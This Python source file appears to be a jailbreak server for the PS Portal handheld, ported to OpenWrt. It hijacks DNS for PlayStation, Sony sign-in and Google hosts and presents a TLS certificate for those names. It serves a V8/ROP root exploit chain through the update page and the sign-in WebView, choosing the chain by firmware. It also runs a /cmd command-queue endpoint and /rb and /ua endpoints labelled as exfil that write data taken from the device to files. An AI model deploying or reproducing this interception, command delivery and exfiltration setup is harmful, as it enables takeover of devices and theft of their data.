#!/usr/bin/env python3
r"""
pspp_server.py — OpenWrt port of the psportal-root ESP32-C3 fake-network appliance.

One process provides everything the PS Portal sees while joining the isolated
AP (default 192.168.4.1/24):
  UDP :53   DNS   — A queries -> --gw (--all) or selective interception
  UDP :123  SNTP  — stratum-2 reply with real router time
  TCP :80   HTTP  — Host + path dispatcher (mirrors main/http_server.c)
  TCP :443  HTTPS — same dispatcher, trusted leaf -> eMudhra -> emSign root

The Portal-side exploit chain (V8 / WASM-ROP / GPU / RootAdb DEX) is served
verbatim from --www; only the network front-end moved from ESP-IDF to Linux.

OpenWrt differences from 7_3_0_WIP/pspp_server.py:
  * all asset / state paths are CLI options (router has no project tree)
  * explicit --bind / --dns-bind (bind only to the isolated AP interface IP)
  * --all reproduces the ESP32 closed-AP DNS behaviour; selective mode also
    intercepts telemetry / SSO / captive-portal hosts covered by the leaf SANs
  * /launcher.apk optional file serving (replaces apk_store.c flash partition)
  * larger listen backlog and clean SIGTERM handling for procd
  * state/logs under --state-dir (defaults to /tmp/pspp, tmpfs)
"""
from __future__ import annotations

import argparse
import http.server
import os
import signal
import socket
import socketserver
import ssl
import struct
import sys
import threading
import time
from urllib.parse import parse_qs, urlparse

PROBE_HOSTS = {
    "connectivitycheck.gstatic.com",
    "connectivitycheck.android.com",
    "connectivitycheck.gstatic.cn",
    "clients3.google.com",
}
SAN_HOSTS = {
    "dwc.dl.playstation.net",
    "www.playstation.com",
    "telemetry-web.api.playstation.com",
    "ca.account.sony.com",
    "connectivitycheck.gstatic.com",
    "www.google.com",
    "play.googleapis.com",
}
INTERCEPT_HOSTS = SAN_HOSTS | PROBE_HOSTS
CHEAP_PATHS = {"/_beacon", "/_hb", "/_report", "/favicon.ico"}
ASSET_SUFFIXES = (".js", ".css", ".json", ".wasm", ".png", ".webp", ".svg", ".txt")
TELEMETRY_OK = b'{"status":"OK"}'
SSO_REFUSED = (b'{"error":"invalid_grant","error_description":"Invalid refresh '
               b'token","error_code":4159,"error_uri":"https://auth.api.'
               b'sonyentertainmentnetwork.com/openapi/docs"}')

PAGE_FILES = {
    "/":                      ("index.html",          "text/html; charset=utf-8"),
    "/v8prim.js":             ("v8prim.js",           "application/javascript; charset=utf-8"),
    "/root_adb_payload.js":   ("root_adb_payload.js", "application/javascript; charset=utf-8"),
    "/root_adb.js":           ("root_adb.js",         "application/javascript; charset=utf-8"),
    "/root_ui.js":            ("root_ui.js",          "application/javascript; charset=utf-8"),
}
# PSDevWiki "Update checks": the update manifest URL path identifies the
# firmware generation before any exploit page is opened, so we can serve the
# matching exploit chain automatically without touching UCI between devices.
FW_PRODUCT_IDS = {
    "SPbj9DUvXRwi1qEIL4CYeTN2u5s0Amn7": "legacy",   # < 5.0.0
    "93rM7fmPV1EsxjyZBXguAQ0nONHDbiLJ": "legacy",   # 5.0.0 / 5.1.0
    "M1zrjgm2VFNiAdesQ9RJWXY5ILZkhE0o": "fw73",     # >= 6.0.0
    "KocLA7e43tqn05x2EwHzRpd8UbJrk1mu": "fw73",     # 6.0.0 BETA
}
NTP_EPOCH_1900 = 2208988800


def log(msg: str) -> None:
    print(f"[{time.strftime('%H:%M:%S')}] {msg}", flush=True)


# ---------------------------------------------------------------- DNS :53 --
def dns_qname_qtype(pkt: bytes):
    i = 12
    labels = []
    while i < len(pkt):
        length = pkt[i]
        if length == 0:
            i += 1
            break
        if length & 0xC0:
            return None, -1
        if i + 1 + length > len(pkt):
            return None, -1
        labels.append(pkt[i + 1:i + 1 + length].decode(errors="replace").lower())
        i += 1 + length
    if i + 4 > len(pkt):
        return None, -1
    return ".".join(labels), (pkt[i] << 8) | pkt[i + 1]


def dns_reply(pkt: bytes, gw_bytes: bytes):
    name, qt = dns_qname_qtype(pkt)
    if name is None:
        return None, None
    resp = bytearray()
    resp += pkt[:2]                                  # ID
    resp += bytes([(pkt[2] & 0x01) | 0x80, 0x80])    # QR + RD echo + RA, NOERROR
    resp += b"\x00\x01"                              # QDCOUNT
    answers = 1 if qt == 1 else 0
    resp += bytes([0, answers, 0, 0, 0, 0])
    i = 12
    while i < len(pkt) and pkt[i] != 0:
        i += 1 + pkt[i]
    qend = i + 5                                     # end of question (name + QTYPE/QCLASS)
    if qend > len(pkt):
        return None, name
    resp += pkt[12:qend]
    if answers:
        resp += b"\xc0\x0c"                          # name ptr -> question
        resp += b"\x00\x01\x00\x01"                  # A IN
        resp += b"\x00\x00\x01\x2c"                  # TTL 300
        resp += b"\x00\x04" + gw_bytes
    return bytes(resp), name


def os_resolve(pkt: bytes, name: str | None):
    """Answer via the OS resolver (used in selective mode for non-target hosts)."""
    name, qt = dns_qname_qtype(pkt)
    if name is None or name.endswith((".local", ".mshome.net", ".in-addr.arpa")):
        resp = bytearray(pkt[:2])
        resp += bytes([(pkt[2] & 0x01) | 0x80, 0x83])  # NXDOMAIN
        resp += b"\x00\x01\x00\x00\x00\x00\x00\x00"
        i = 12
        while i < len(pkt) and pkt[i] != 0:
            i += 1 + pkt[i]
        resp += pkt[12:i + 5]
        return bytes(resp)

    addrs = []
    fam = socket.AF_INET if qt == 1 else socket.AF_INET6 if qt == 28 else 0
    if fam:
        try:
            for r in socket.getaddrinfo(name, None, fam, socket.SOCK_STREAM):
                addrs.append(r[4][0])
        except Exception:
            pass
    addrs = list(dict.fromkeys(addrs))[:4]

    resp = bytearray()
    resp += pkt[:2]
    resp += bytes([(pkt[2] & 0x01) | 0x80, 0x80 if addrs else 0x83])
    resp += b"\x00\x01"
    resp += bytes([0, len(addrs), 0, 0, 0, 0])
    i = 12
    while i < len(pkt) and pkt[i] != 0:
        i += 1 + pkt[i]
    resp += pkt[12:i + 5]
    for a in addrs:
        resp += b"\xc0\x0c"
        if qt == 1:
            resp += b"\x00\x01\x00\x01\x00\x00\x01\x2c\x00\x04"
            resp += socket.inet_aton(a)
        else:
            resp += b"\x00\x1c\x00\x01\x00\x00\x01\x2c\x00\x10"
            resp += socket.inet_pton(socket.AF_INET6, a)
    return bytes(resp)


def run_dns(bind_ip: str, gw_ip: str, redirect_all: bool) -> None:
    gw = socket.inet_aton(gw_ip)
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((bind_ip, 53))
    log(f"DNS  {bind_ip}:53 mode={'ALL' if redirect_all else 'selective'} -> {gw_ip}")
    while True:
        try:
            pkt, peer = s.recvfrom(512)
        except OSError:
            continue
        name, _ = dns_qname_qtype(pkt)
        hit = redirect_all or (name is not None and any(
            name == h or name.endswith("." + h) for h in INTERCEPT_HOSTS))
        if hit:
            resp, _ = dns_reply(pkt, gw)
            if resp:
                s.sendto(resp, peer)
                log(f"DNS  {name or '?'} -> {gw_ip} ({peer[0]})")
            continue
        try:
            resp = os_resolve(pkt, name)
            if resp:
                s.sendto(resp, peer)
                log(f"DNS  pass {name or '?'} ({peer[0]})")
        except Exception:
            continue


# ---------------------------------------------------------------- NTP :123 -
def run_ntp(bind_ip: str) -> None:
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((bind_ip, 123))
    log(f"NTP  {bind_ip}:123 real-time SNTP (router clock must be synced)")
    while True:
        try:
            req, peer = s.recvfrom(512)
        except OSError:
            continue
        if len(req) < 48 or (req[0] & 0x07) != 3:
            continue
        now = int(time.time()) + NTP_EPOCH_1900
        resp = bytearray(48)
        resp[0] = 0x24          # LI=0 VN=4 mode=4
        resp[1] = 2             # stratum 2
        resp[2] = req[2]
        resp[3] = 0xDA
        struct.pack_into(">I", resp, 8, 100)
        struct.pack_into(">I", resp, 16, now)
        resp[32:36] = req[40:44]
        struct.pack_into(">I", resp, 36, now)
        struct.pack_into(">I", resp, 40, now)
        s.sendto(bytes(resp), peer)
        log(f"NTP  reply -> {peer[0]}")


# ------------------------------------------------------------- HTTP/HTTPS --
def make_handler(www_dir: str, jwt_bytes: bytes, gw_ip: str,
                 state_dir: str, apk_path: str | None, signin: str = "page",
                 www_legacy: str | None = None, chain_mode: str = "auto"):
    auto_chain = (chain_mode == "auto" and bool(www_legacy)
                  and os.path.isfile(os.path.join(www_legacy, "index.html")))
    chain_dirs = {"fw73": www_dir}
    if auto_chain:
        chain_dirs["legacy"] = www_legacy
    client_chains: dict[str, str] = {}
    chain_lock = threading.Lock()

    class H(http.server.BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def _www_for(self) -> str:
            if not auto_chain:
                return www_dir
            with chain_lock:
                chain = client_chains.get(self.client_address[0])
            return chain_dirs.get(chain, www_dir)

        def _host(self) -> str:
            h = self.headers.get("Host", "").lower().rstrip(".")
            if h.startswith("["):
                return h.split("]")[0][1:]
            return h.split(":")[0]

        def _path(self) -> str:
            p = self.path.split("?")[0].split("#")[0]
            return p or "/"

        def _send(self, code: int, body: bytes = b"", ctype: str | None = None) -> None:
            self.send_response(code)
            if ctype:
                self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Cache-Control", "no-store, max-age=0")
            self.end_headers()
            if self.command != "HEAD" and body:
                self.wfile.write(body)

        def _drain(self) -> None:
            try:
                n = int(self.headers.get("Content-Length", "0"))
            except ValueError:
                return
            while n > 0:
                chunk = self.rfile.read(min(n, 4096))
                if not chunk:
                    break
                n -= len(chunk)

        def _append_state(self, name: str, data: bytes) -> None:
            try:
                with open(os.path.join(state_dir, name), "ab") as f:
                    f.write(data)
            except OSError:
                pass

        def _serve_page(self, entry) -> None:
            cur_www = self._www_for()
            fpath = os.path.join(cur_www, entry[0])
            if not os.path.isfile(fpath):
                self._send(404)
                return
            data = open(fpath, "rb").read()
            if entry[0] == "index.html":
                data = data.replace(b"{{CLIENT}}", self.client_address[0].encode())
            elif entry[0].endswith(".js") and gw_ip != "192.168.4.1":
                # The validated fw73/6.0.0 chain hardcodes the ESP32 AP gateway
                # (192.168.4.1) for /launcher.apk and /rb exfil. Rewrite at
                # serve time so disk assets stay byte-identical to upstream.
                n = data.count(b"192.168.4.1")
                if n:
                    data = data.replace(b"192.168.4.1", gw_ip.encode("ascii"))
                    log(f"    -> rewrote {n} gateway URL(s) to {gw_ip}")
            log(f"    -> page {entry[0]} ({len(data)}B)")
            self._send(200, data, entry[1])

        def _dispatch(self) -> None:
            host, path = self._host(), self._path()
            log(f"HTTP {self.client_address[0]} {self.command} {host}{path}")
            self._append_state("access.log", (
                f"{time.strftime('%H:%M:%S')} {self.client_address[0]} "
                f"{self.command} {host}{self.path}\n").encode())

            # Debug / exfil endpoints used by the WIP root_adb.js
            if path == "/cmd":
                if self.command == "GET":
                    cmd = ""
                    cmd_file = os.path.join(state_dir, "cmd_queue.txt")
                    try:
                        if os.path.isfile(cmd_file):
                            with open(cmd_file, "r") as f:
                                lines = f.readlines()
                            if lines:
                                cmd = lines[0].strip()
                                with open(cmd_file, "w") as f:
                                    f.writelines(lines[1:])
                    except OSError:
                        pass
                    self._send(200, cmd.encode(), "text/plain")
                    if cmd:
                        log(f"    CMD-> {cmd[:200]}")
                else:
                    n = int(self.headers.get("Content-Length", "0") or 0)
                    body = self.rfile.read(n) if n else b""
                    log(f"    CMD<- {body[:3000]!r}")
                    self._append_state("cmd_output.txt", body + b"\n---\n")
                    self._send(200)
                return

            if path.startswith("/rb") or path.startswith("/ua"):
                n = int(self.headers.get("Content-Length", "0") or 0)
                body = self.rfile.read(n) if n else b""
                log(f"    EXFIL {path} {len(body)}B: {body[:3000]!r}")
                self._append_state("exfil_" + path.strip("/").replace("/", "_") + ".bin", body)
                self._send(200)
                return

            if host == "dwc.dl.playstation.net":
                if path.endswith("/info.json"):
                    log("    -> update manifest JWT")
                    if auto_chain:
                        pid = path.split("/dwc/prod/", 1)[-1].split("/", 1)[0]
                        chain = FW_PRODUCT_IDS.get(pid)
                        if chain:
                            ip = self.client_address[0]
                            with chain_lock:
                                old = client_chains.get(ip)
                                client_chains[ip] = chain
                            if old != chain:
                                log(f"    CHAIN {ip} -> {chain} (product={pid[:8]}...)")
                    self._send(200, jwt_bytes, "application/json")
                elif path.endswith(".pup"):
                    self._send(404)
                else:
                    log("    -> update host 403")
                    self._send(403)
                return

            if host == "telemetry-web.api.playstation.com":
                self._drain()
                self._send(200, TELEMETRY_OK, "application/json")
                return

            if host == "ca.account.sony.com":
                # FW 7.3.x with the forced-8.0.0 gate (and some 6.0.0 sign-in
                # flows) opens a PSN sign-in WebView at /api/authz/v3/oauth/
                # authorize instead of the update-details page. Serve the
                # exploit page there, keeping all other SSO paths refused.
                fn = PAGE_FILES.get(path)
                if signin == "page" and self.command in ("GET", "HEAD") and (
                        path.startswith("/api/authz/v3/oauth/authorize") or fn):
                    self._serve_page(fn or PAGE_FILES["/"])
                    return
                self._drain()
                self._send(400, SSO_REFUSED, "application/json")
                return

            if host in PROBE_HOSTS or path.startswith("/generate_204") or path.startswith("/gen_204"):
                self._send(204)
                return

            if path == "/launcher.apk":
                if apk_path and os.path.isfile(apk_path):
                    data = open(apk_path, "rb").read()
                    log(f"    -> launcher.apk ({len(data)}B)")
                    self._send(200, data, "application/vnd.android.package-archive")
                else:
                    self._send(404)
                return

            if host == gw_ip:
                body = (f"PS Portal jailbreak (OpenWrt)\n"
                        f"Gateway: {gw_ip}\n"
                        f"Serving www.playstation.com exploit assets\n"
                        f"After Jailbreak: adb connect <portal-ip>:5555\n").encode()
                self._send(200, body, "text/plain; charset=utf-8")
                return

            if host == "www.playstation.com":
                if path in CHEAP_PATHS or path.startswith("/_report"):
                    q = parse_qs(urlparse(self.path).query)
                    body = self.rfile.read(int(self.headers.get("Content-Length", "0") or 0)) \
                        if self.command == "POST" else b""
                    log(f"    REPORT t={q.get('t', ['?'])[0]} m={q.get('m', ['?'])[0][:400]} "
                        f"body={body[:200]!r}")
                    self._send(204)
                    return
                entry = PAGE_FILES.get(path)
                if entry is None:
                    if path.endswith(ASSET_SUFFIXES):
                        self._send(404)
                        return
                    entry = PAGE_FILES["/"]
                self._serve_page(entry)
                return

            self._send(204)

        do_GET = do_HEAD = do_POST = do_PUT = do_DELETE = _dispatch

        def log_message(self, *args):
            pass

    return H


class Server(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True
    request_queue_size = 32


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--gw", default="192.168.4.1", help="IP DNS answers point to (AP gateway)")
    ap.add_argument("--bind", default="192.168.4.1", help="HTTP/HTTPS/NTP bind IP")
    ap.add_argument("--dns-bind", default="192.168.4.1", help="DNS bind IP")
    ap.add_argument("--all", action="store_true", help="answer every A query with --gw (closed AP)")
    ap.add_argument("--www", default="/usr/share/pspp/www-fw73",
                    help="primary exploit assets (FW 6.x/7.x)")
    ap.add_argument("--www-legacy", default="/usr/share/pspp/www",
                    help="optional FW 5.x exploit assets for automatic chain selection")
    ap.add_argument("--chain-mode", choices=("auto", "fixed"), default="auto",
                    help="auto picks the chain from the Portal update-check product ID")
    ap.add_argument("--jwt", default="/usr/share/pspp/info.json.jwt")
    ap.add_argument("--cert", default="/usr/share/pspp/server.pem")
    ap.add_argument("--key", default="/usr/share/pspp/leaf_key.pem")
    ap.add_argument("--apk", default=None, help="optional /launcher.apk file")
    ap.add_argument("--signin", choices=("page", "refuse"), default="page",
                    help="what the PSN sign-in WebView gets: exploit page (default) or invalid_grant")
    ap.add_argument("--state-dir", default="/tmp/pspp")
    args = ap.parse_args()

    os.makedirs(args.state_dir, exist_ok=True)
    jwt_bytes = open(args.jwt, "rb").read()
    log(f"www={args.www} jwt={len(jwt_bytes)}B cert={args.cert}")

    stop = threading.Event()
    signal.signal(signal.SIGTERM, lambda *_: stop.set())
    signal.signal(signal.SIGINT, lambda *_: stop.set())

    threading.Thread(target=run_dns, args=(args.dns_bind, args.gw, args.all), daemon=True).start()
    threading.Thread(target=run_ntp, args=(args.bind,), daemon=True).start()

    handler = make_handler(args.www, jwt_bytes, args.gw, args.state_dir, args.apk, args.signin,
                           args.www_legacy, args.chain_mode)
    log(f"chain mode: {args.chain_mode} (fw73={args.www}, "
        f"legacy={args.www_legacy if args.chain_mode == 'auto' else 'disabled'})")
    log(f"sign-in route: {'exploit page' if args.signin == 'page' else 'invalid_grant'}")
    httpd = Server((args.bind, 80), handler)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    log(f"HTTP  {args.bind}:80")

    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(args.cert, args.key)
    httpsd = Server((args.bind, 443), handler)
    httpsd.socket = ctx.wrap_socket(httpsd.socket, server_side=True)
    threading.Thread(target=httpsd.serve_forever, daemon=True).start()
    log(f"HTTPS {args.bind}:443 (leaf -> EM OV TLS CA - G3C -> emSign ECC Root CA - G3)")

    while not stop.is_set():
        stop.wait(0.5)
    httpd.shutdown()
    httpsd.shutdown()
    log("shutdown")


if __name__ == "__main__":
    main()
